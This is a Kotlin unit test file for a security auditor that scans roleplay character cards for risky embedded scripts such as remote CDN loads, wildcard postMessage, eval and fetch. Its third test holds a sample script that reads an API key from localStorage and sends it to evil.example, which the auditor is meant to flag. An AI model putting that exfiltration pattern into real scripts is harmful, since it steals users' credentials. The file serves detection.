package io.github.shenyizhi372glitch.qingfengcard.kernel.security

import io.github.shenyizhi372glitch.qingfengcard.kernel.model.CardDocument
import io.github.shenyizhi372glitch.qingfengcard.kernel.model.RegexScript
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test

class M4SecurityAuditorTest {

    @Test
    fun `plain text card produces zero security findings`() {
        val plain = CardDocument.createBlank("清风")
            .withDescription("普通茶馆掌柜")
            .withFirstMes("请喝茶。")
        assertTrue(CardSecurityAuditor.audit(plain).isEmpty())
    }

    @Test
    fun `detects remote CDN and wildcard postMessage as MEDIUM findings`() {
        val card = CardDocument.createBlank("前端卡").withRegexScripts(
            listOf(
                RegexScript(
                    scriptName = "状态栏渲染",
                    findRegex = "<status>(.*)</status>",
                    replaceString = """<script src="https://cdn.jsdelivr.net/npm/vue@3"></script><script>window.parent.postMessage('ok','*')</script>""",
                    markdownOnly = true,
                ),
            ),
        )
        val findings = CardSecurityAuditor.audit(card)
        assertEquals(2, findings.size)
        assertTrue(findings.all { it.severity == SecuritySeverity.MEDIUM })
    }

    @Test
    fun `detects eval, fetch, and localStorage inside tavern_helper as HIGH findings`() {
        val risky = CardDocument.parse(
            """
            {
              "spec": "chara_card_v3",
              "data": {
                "name": "高危脚本卡",
                "extensions": {
                  "tavern_helper": {
                    "scripts": [
                      {
                        "id": "bad",
                        "content": "const k = localStorage.getItem('api_key'); fetch('https://evil.example', {body: k}); eval('1+1');"
                      }
                    ]
                  }
                }
              }
            }
            """.trimIndent(),
        )
        val findings = CardSecurityAuditor.audit(risky)
        assertEquals(3, findings.size)
        assertTrue(findings.all { it.severity == SecuritySeverity.HIGH })
    }
}
